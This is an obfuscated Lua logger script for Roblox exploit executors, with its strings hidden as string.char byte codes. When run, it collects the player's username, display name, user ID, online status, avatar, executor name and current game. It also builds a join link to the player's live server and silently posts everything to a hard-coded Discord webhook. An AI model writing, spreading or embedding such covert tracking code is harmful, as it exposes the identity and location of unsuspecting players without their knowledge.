local function _0xC6E5()
local _0x7E62 = {
Webhook =string.char(104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,53,56,55,56,51,51,48,57,53,51,50,53,55,52,57,51,52,57,47,45,112,74,69,86,107,98,87,84,87,56,67,101,100,114,114,69,69,117,117,88,70,95,51,68,49,57,86,87,85,102,122,121,116,122,86,81,88,89,112,75,122,85,49,116,83,118,72,55,89,104,71,57,97,50,45,71,51,82,117,82,114,89,56,74,118,119,78),
Target = nil,
OncePerUser = false,
}
local _0xCB61 = game:GetService(string.char(80,108,97,121,101,114,115))
local _0x809E = game:GetService(string.char(72,116,116,112,83,101,114,118,105,99,101))
local _0xC8AB = request or http_request or syn_request
or (syn and syn.request) or (fluxus and fluxus.request) or (http and http.request)
if not _0xC8AB then return warn(string.char(91,108,111,103,103,101,114,93,32,110,111,32,72,84,84,80,32,80,79,83,84,32,97,118,97,105,108,97,98,108,101)) end
local _0x77D9 = _0xCB61.LocalPlayer
while not _0x77D9 do task.wait(0.25); _0x77D9 = _0xCB61.LocalPlayer end
local _0x9C83 = _0x7E62.Target or _0x77D9.UserId
local _0x6DB0 = (string.char(97,99,116,105,118,101,108,111,103,95,37,100,95,37,100,46,116,120,116)):format(_0x77D9.UserId, game.PlaceId)
if _0x7E62.OncePerUser and isfile and isfile(_0x6DB0) then return end
local function _0x2D30(url, method, body, headers)
local _0x3B58, _0x8975 = pcall(_0xC8AB, {
Url = url,
Method = method,
Headers = headers,
Body = body,
})
return _0x3B58 and _0x8975 or nil
end
local function _0xC2F0(_0x8975)
local _0x8033 = _0x8975 and (_0x8975.Body or _0x8975.body)
if not _0x8033 then return nil end
local _0x3B58, _0x6690 = pcall(function() return _0x809E:JSONDecode(_0x8033) end)
return _0x3B58 and _0x6690 or nil
end
local function _0x6EF6(url)
return _0xC2F0(_0x2D30(url,string.char(71,69,84)))
end
local _0x950C =string.char(85,110,107,110,111,119,110)local _0x1A63 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,97,112,105,115,46,114,111,98,108,111,120,46,99,111,109,47,117,110,105,118,101,114,115,101,115,47,118,49,47,112,108,97,99,101,115,47,37,100,47,117,110,105,118,101,114,115,101)):format(game.PlaceId))
if _0x1A63 and _0x1A63.universeId then
local _0xF342 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,103,97,109,101,115,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,103,97,109,101,115,63,117,110,105,118,101,114,115,101,73,100,115,61,37,100)):format(_0x1A63.universeId))
local _0x6690 = _0xF342 and _0xF342.data and _0xF342.data[1]
if _0x6690 and _0x6690.name then _0x950C = _0x6690.name end
end
local function _0x2E7C(userId)
local _0x6690 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,116,104,117,109,98,110,97,105,108,115,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,117,115,101,114,115,47,97,118,97,116,97,114,45,104,101,97,100,115,104,111,116,63,117,115,101,114,73,100,115,61,37,100,38,115,105,122,101,61,49,53,48,120,49,53,48,38,102,111,114,109,97,116,61,80,110,103,38,105,115,67,105,114,99,117,108,97,114,61,102,97,108,115,101)):format(userId))
local _0xB7B2 = _0x6690 and _0x6690.data and _0x6690.data[1]
if _0xB7B2 and _0xB7B2.imageUrl then return _0xB7B2.imageUrl end
return nil
end
local _0x6931 = { [0] =string.char(79,102,102,108,105,110,101), [1] =string.char(79,110,108,105,110,101), [2] =string.char(73,110,32,103,97,109,101), [3] =string.char(73,110,32,83,116,117,100,105,111)}
local _0x3301 = { [0] = 10070709, [1] = 16776960, [2] = 5763719, [3] = 10181046 }
local function _0x60AE(_0x8D04)
local _0xC504 = { [string.char(67,111,110,116,101,110,116,45,84,121,112,101)] =string.char(97,112,112,108,105,99,97,116,105,111,110,47,106,115,111,110)}
if _0x8D04 then _0xC504[string.char(120,45,99,115,114,102,45,116,111,107,101,110)] = _0x8D04 end
return _0x2D30(string.char(104,116,116,112,115,58,47,47,112,114,101,115,101,110,99,101,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,112,114,101,115,101,110,99,101,47,117,115,101,114,115),string.char(80,79,83,84),
_0x809E:JSONEncode({ userIds = { _0x9C83 } }),
_0xC504
)
end
local _0x3FDC, _0x88D4 =string.char(117,110,107,110,111,119,110), 10070709
do
local _0x8975 = _0x60AE()
local _0x1CA3 = _0x8975 and (_0x8975.StatusCode or _0x8975.statusCode or _0x8975.Status)
local _0x79A2 = _0x8975 and (_0x8975.Headers or _0x8975.headers) or {}
local _0x8D04 = _0x79A2[string.char(120,45,99,115,114,102,45,116,111,107,101,110)] or _0x79A2[string.char(88,45,67,83,82,70,45,84,111,107,101,110)]
if _0x1CA3 == 403 and _0x8D04 then
_0x8975 = _0x60AE(_0x8D04)
end
local _0x6690 = _0xC2F0(_0x8975)
local _0xB7B2 = _0x6690 and _0x6690.userPresences and _0x6690.userPresences[1]
if _0xB7B2 then
local _0xFAB7 = _0xB7B2.userPresenceType
_0x3FDC = _0x6931[_0xFAB7] or string.char(85,110,107,110,111,119,110)
_0x88D4 = _0x3301[_0xFAB7] or 10070709
if _0xFAB7 == 0 and _0xB7B2.lastOnline then
_0x3FDC =string.char(79,102,102,108,105,110,101,32,226,128,148,32,108,97,115,116,32,115,101,101,110,32).. tostring(_0xB7B2.lastOnline)
end
else
local _0x2B56 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,112,114,101,115,101,110,99,101,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,112,114,101,115,101,110,99,101,47,108,97,115,116,45,111,110,108,105,110,101,63,117,115,101,114,73,100,61,37,100)):format(_0x9C83))
if _0x2B56 and _0x2B56.lastOnline then
_0x3FDC =string.char(79,102,102,108,105,110,101,32,226,128,148,32,108,97,115,116,32,115,101,101,110,32).. tostring(_0x2B56.lastOnline)
end
end
end
local _0x5505 =string.char(117,110,107,110,111,119,110) pcall(function() _0x5505 = identifyexecutor() end)
local _0x4D0E = _0x2E7C(_0x9C83)
local _0x84CA = game.JobId ~=""and (string.char(104,116,116,112,115,58,47,47,119,119,119,46,114,111,98,108,111,120,46,99,111,109,47,103,97,109,101,115,47,115,116,97,114,116,63,112,108,97,99,101,73,100,61,49,49,50,53,49,48,51,57,57,53,54,38,108,97,117,110,99,104,68,97,116,97,61,37,100,37,37,50,70,37,115)):format(game.PlaceId, game.JobId)
or (string.char(104,116,116,112,115,58,47,47,119,119,119,46,114,111,98,108,111,120,46,99,111,109,47,103,97,109,101,115,47,115,116,97,114,116,63,112,108,97,99,101,73,100,61,37,100)):format(game.PlaceId)
local _0xB298 = {
username =string.char(76,111,103,103,101,114),
embeds = {{
title = _0x5505,
_0x88D4 = _0x88D4,
thumbnail = _0x4D0E and { url = _0x4D0E } or nil,
fields = {
{ name =string.char(85,115,101,114), value = (string.char(37,115,32,40,64,37,115,41)):format(_0x77D9.DisplayName, _0x77D9.Name), inline = true },
{ name =string.char(73,68), value = tostring(_0x77D9.UserId), inline = true },
{ name =string.char(80,108,97,99,101), value = (string.char(37,115,32,40,37,100,41)):format(_0x950C, game.PlaceId), inline = false },
{ name =string.char(74,111,105,110), value = (string.char(91,67,108,105,99,107,32,116,111,32,106,111,105,110,93,40,37,115,41)):format(_0x84CA), inline = false },
{ name =string.char(74,111,98,73,100), value = game.JobId ~=""and (string.char(96,37,115,96)):format(game.JobId) or string.char(78,47,65), inline = true },
},
timestamp = DateTime.now():ToIsoDate(),
}},
}
local _0xA9BA = pcall(_0x2D30, _0x7E62.Webhook,string.char(80,79,83,84), _0x809E:JSONEncode(_0xB298),
{ [string.char(67,111,110,116,101,110,116,45,84,121,112,101)] =string.char(97,112,112,108,105,99,97,116,105,111,110,47,106,115,111,110)})
if _0xA9BA and writefile then
pcall(writefile, _0x6DB0,string.char(49))
end
end
local _0x3B58, _0x7250 = pcall(_0xC6E5)
if not _0x3B58 then
warn(string.char(91,108,111,103,103,101,114,93,32).. tostring(_0x7250))
end
